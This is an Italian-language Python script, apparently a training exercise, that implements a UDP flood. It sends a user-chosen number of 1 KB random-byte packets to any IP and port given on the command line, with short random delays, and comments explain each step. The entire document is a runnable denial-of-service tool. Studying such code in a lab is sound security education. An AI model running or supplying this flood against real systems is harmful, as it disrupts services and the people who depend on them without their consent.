"""
L'esercizio di oggi è scrivere un programma in Python che simuli un UDP flood, 
ovvero l'invio massivo di richieste UDP verso una macchina target che è in 
ascolto su una porta UDP casuale (nel nostro caso un DoS.  

"""

import sys #modulo per leggere dalla riga di comando
import socket #modulo per creare connessione di rete
import random #modulo per generare dati casuali
import time #modulo per gestire il ritardo (sleep)

if len(sys.argv) != 4: #si effettua un controllo che la lista degli argomenti siano 4 
    print("Usage: python esercizio.py <ip> <porta> <numero_pacchetti>")
    sys.exit(254) #se così non fosse si esce con codice 254

ip    = sys.argv[1] #parametro ip
porta = sys.argv[2] #porta
npack = int(sys.argv[3]) #pacchetti da inviare (10)


s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM) #creazione del socket  (ip, udp)
s.connect((ip, int(porta))) #connessione con i paramentri

for i in range(npack): #qui viene generato un paccheto da 1kb
    packet = random.randbytes(1024)  
    s.send(packet) #invio del pacchetto all'ip tramire la porta indicata
    print(f"Inviato pacchetto {i + 1}/{npack} a {ip}:{porta}")

    time_casuale = random.randint(0, 100)  # Generazione di un numero  tra 0 e 100 millisecondi
    time_casuale = float(time_casuale) / 1000.0 
    print(f"Ritardo casuale di {time_casuale:.2f} secondi prima dell'invio del pacchetto {i + 1}")
    time.sleep(time_casuale)  # sospensione del tempo stabilito in time_casuale

s.close() #chiusura del socket
print("Tutti i pacchetti sono stati inviati.") #conferma dell'invio pacchetti

